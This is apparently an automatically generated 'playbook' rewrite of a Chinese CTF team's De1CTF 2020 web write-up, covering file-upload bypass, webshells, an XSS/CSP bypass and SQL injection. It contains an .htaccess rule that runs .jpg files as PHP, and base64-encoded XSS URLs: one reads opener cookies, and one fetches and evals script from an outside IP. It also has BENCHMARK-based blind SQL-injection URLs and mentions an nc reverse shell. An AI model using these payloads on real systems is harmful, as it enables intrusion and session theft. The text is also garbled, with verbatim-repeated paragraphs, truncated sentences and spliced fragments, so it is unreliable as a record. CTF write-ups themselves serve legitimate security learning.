# de1ctf 2020 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2EC34701E37B41F5`
> Repository: r3kapig/writeup
> Original path: 20200508-de1ctf/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20200508-de1ctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 20200508 De 1 CTF
**Difficulty:** 

## Description

考察上传绕过，一是在上传.htaccess时对关键字进行绕过，二是在传马时对<?php进行绕过。 构造.htaccess如下： 将jpg解析为php，绕过关键字过滤上传。 由于是php5.4可以利用<?=替代<?php，上传一句话即可。

## Concept

考察上传绕过，一是在上传.htaccess时对关键字进行绕过，二是在传马时对<?php进行绕过。 构造.htaccess如下： 将jpg解析为php，绕过关键字过滤上传。 由于是php5.4可以利用<?=替代<?php，上传一句话即可。

## Objective

Reproduce the documented solution for de1ctf 2020 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- check in
- Hard_pentest_1
- Animal Crossing
- Animal Crossing (command 2)

## Tools

curl, netcat, python, pwntools, file, ida, pycryptodome, z3, sage

## Phases

### analysis: check in

考察上传绕过，一是在上传.htaccess时对关键字进行绕过，二是在传马时对<?php进行绕过。 构造.htaccess如下： 将jpg解析为php，绕过关键字过滤上传。 由于是php5.4可以利用<?=替代<?php，上传一句话即可。

**Expected:** AddType application/x-httpd-p\
hp .jpg

### analysis: Hard_pentest_1

Burpsuite观察到服务器是Windows，可以用ntfs流绕php后缀shell.php::$DATA shell参考这篇文章：https://www.leavesongs.com/PENETRATION/webshell-without-alphanum.html#\_4 上传该shell之后，再写入一个普通的shell，即可蚁剑连接，并且上传nc反弹shell。 共享文件里有压缩包需要密码。 同时组策略泄漏了组管理员密码。 解密脚本参考文章：https://3gstudent.github.io/3gstudent.github.io/%E5%9F%9F%E6%B8%97%E9%80%8F-%E5%88%A9%E7%94%A8SYSVOL%E8%BF%98%E5%8E%9F%E7%BB%84%E7%AD%96%E7%95%A5%E4%B8%AD%E4%BF%9D%E5%AD%98%E7%9A%84%E5%AF%86%E7%A0%81/

### analysis: Animal Crossing

比赛期间没做出来，结束了突然有点思路了 绕ast+静态。window对象所有方法都能调，同时封锁了属性的调用 open可用，调到子页面直接打opener的资源就能避开父的属性调用了 看到有一半flag肯定后面还有东西。打一下源码，看看hint里的admin行为是想表达个啥 看到这里，心想比赛结束了也就没继续了(工作量太大哭惹 可以看到管理员页面加载了很多img，但是直接会访问500。 很明显它这个意思就是想让我们拿到这些图片，我们得想办法找个能sreenshot的库，参考出题人的html2canvas：https://github.com/niklasvh/html2canvas，拉一个min出来就够用了 本地测试一下min的截图功能没有被阉割，nice 剩下就是过CSP，self不能直接script引入外源库文件。但可以把png作为js文件加载来用，default-src script-src指定self都可过。之前有个google-jsonp的csp bypass，思路类似都是把自己当作跳板了 把截图内容作为图片再次上传到upload，回调出来的url发到http-log就能读到剩

Documented artifact:
http://{target_ip}:8848/passport?image=%2Fstatic%2Fhead.jpg&island=aa&fruit=aa"&name=url&data=amF2YXNjcmlwdDphbGVydChvcGVuZXIuZG9jdW1lbnQuY29va2llKQ==%27%3b%0aopen(atob(data))%3b%2F%2F

### analysis: Animal Crossing (command 2)

比赛期间没做出来，结束了突然有点思路了 绕ast+静态。window对象所有方法都能调，同时封锁了属性的调用 open可用，调到子页面直接打opener的资源就能避开父的属性调用了 看到有一半flag肯定后面还有东西。打一下源码，看看hint里的admin行为是想表达个啥 看到这里，心想比赛结束了也就没继续了(工作量太大哭惹 可以看到管理员页面加载了很多img，但是直接会访问500。 很明显它这个意思就是想让我们拿到这些图片，我们得想办法找个能sreenshot的库，参考出题人的html2canvas：https://github.com/niklasvh/html2canvas，拉一个min出来就够用了 本地测试一下min的截图功能没有被阉割，nice 剩下就是过CSP，self不能直接script引入外源库文件。但可以把png作为js文件加载来用，default-src script-src指定self都可过。之前有个google-jsonp的csp bypass，思路类似都是把自己当作跳板了 把截图内容作为图片再次上传到upload，回调出来的url发到http-log就能读到剩

Documented artifact:

<img src="/island/test_24.p

### analysis: Animal Crossing (command 3)

比赛期间没做出来，结束了突然有点思路了 绕ast+静态。window对象所有方法都能调，同时封锁了属性的调用 open可用，调到子页面直接打opener的资源就能避开父的属性调用了 看到有一半flag肯定后面还有东西。打一下源码，看看hint里的admin行为是想表达个啥 看到这里，心想比赛结束了也就没继续了(工作量太大哭惹 可以看到管理员页面加载了很多img，但是直接会访问500。 很明显它这个意思就是想让我们拿到这些图片，我们得想办法找个能sreenshot的库，参考出题人的html2canvas：https://github.com/niklasvh/html2canvas，拉一个min出来就够用了 本地测试一下min的截图功能没有被阉割，nice 剩下就是过CSP，self不能直接script引入外源库文件。但可以把png作为js文件加载来用，default-src script-src指定self都可过。之前有个google-jsonp的csp bypass，思路类似都是把自己当作跳板了 把截图内容作为图片再次上传到upload，回调出来的url发到http-log就能读到剩

Documented artifact:
http://{target_ip}:8848/passport?image=%2Fstatic%2Fhead.jpg&island=aa&fruit=aa&name=url&data=amF2YXNjcmlwdDpmZXRjaCgnaHR0cDovLzEzNC4xNzUuMjMxLjExMzo4ODQ4L3N0YXRpYy9pbWFnZXMvMDIwYTQ1NDJiZDU5MmQ3MWYwM2MyN2Q3ZjdkOWRlZmQucG5nJykudGhlbihyZXM9PnJlcy50ZXh0KCkpLnRoZW4odHh0PT5ldmFsKHR4dCkp%27%3b%0aopen(atob(data))%3b%2F%2F

### analysis: mixture

首先是一个登录界面，尝试了： 发现会提取最大最小值，证明这个地方写法如下： 利用benchmark延时注入可以得到，库名： Information_schema,mysql,performance_schema,sys,test 表名 member,users 字段 member: id,username,password users: id,username,money 爆破密码： 18a960a3a0b3554b314ebe77fe545c85 Md5解密goodlucktoyou 在select.php里面可以任意读取其他php的源码，发现在select.php里面有一个函数Minclude admin.php里面暴露了phpinfo() 了解到这是一个出题人自己写的扩展，扩展位置在 使用curl命令 下载带有Minclude.so源码的网页，放入Winhex，从elf头7f 45 4c 46开始截取到末尾，获得完整的Minclude.so十六进制文件。 任意读之后，拿到 Minclude.so 需要利用其中的栈溢出，可以任意读出 maps 从而获取到地址，然后就是 rop 了。

Documented artifact:
http://{target_ip}/member.php?orderby=limit 0,1 procedure analyse(1,1);

**Expected:** order by id + $_GET[‘orderby’]
...
第二种方法：直接利用Classloader也可以打通,python发送
...
和
...
### stl_container
...
### code_runner

找pattern，针对每个 pattern 写解决方案就好了

### analysis: mixture (command 2)

首先是一个登录界面，尝试了： 发现会提取最大最小值，证明这个地方写法如下： 利用benchmark延时注入可以得到，库名： Information_schema,mysql,performance_schema,sys,test 表名 member,users 字段 member: id,username,password users: id,username,money 爆破密码： 18a960a3a0b3554b314ebe77fe545c85 Md5解密goodlucktoyou 在select.php里面可以任意读取其他php的源码，发现在select.php里面有一个函数Minclude admin.php里面暴露了phpinfo() 了解到这是一个出题人自己写的扩展，扩展位置在 使用curl命令 下载带有Minclude.so源码的网页，放入Winhex，从elf头7f 45 4c 46开始截取到末尾，获得完整的Minclude.so十六进制文件。 任意读之后，拿到 Minclude.so 需要利用其中的栈溢出，可以任意读出 maps 从而获取到地址，然后就是 rop 了。

Documented artifact:
http://{target_ip}/member.php?orderby=,ISNULL(CASE%20WHEN%20(1=1)%20THEN%20BENCHMARK(2000000,SHA1(123))%20ELSE%202%20END)

**Expected:** order by id + $_GET[‘orderby’]
...
第二种方法：直接利用Classloader也可以打通,python发送
...
和
...
### stl_container
...
### code_runner

找pattern，针对每个 pattern 写解决方案就好了

### analysis: mixture (command 3)

首先是一个登录界面，尝试了： 发现会提取最大最小值，证明这个地方写法如下： 利用benchmark延时注入可以得到，库名： Information_schema,mysql,performance_schema,sys,test 表名 member,users 字段 member: id,username,password users: id,username,money 爆破密码： 18a960a3a0b3554b314ebe77fe545c85 Md5解密goodlucktoyou 在select.php里面可以任意读取其他php的源码，发现在select.php里面有一个函数Minclude admin.php里面暴露了phpinfo() 了解到这是一个出题人自己写的扩展，扩展位置在 使用curl命令 下载带有Minclude.so源码的网页，放入Winhex，从elf头7f 45 4c 46开始截取到末尾，获得完整的Minclude.so十六进制文件。 任意读之后，拿到 Minclude.so 需要利用其中的栈溢出，可以任意读出 maps 从而获取到地址，然后就是 rop 了。

```bash
/usr/local/lib/php/extensions/no-debug-non-zts-20170718/Minclude.so
```

**Expected:** order by id + $_GET[‘orderby’]
...
第二种方法：直接利用Classloader也可以打通,python发送
...
和
...
### stl_container
...
### code_runner

找pattern，针对每个 pattern 写解决方案就好了

## Source

- Repository: `r3kapig/writeup`
- Path: `20200508-de1ctf/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20200508-de1ctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
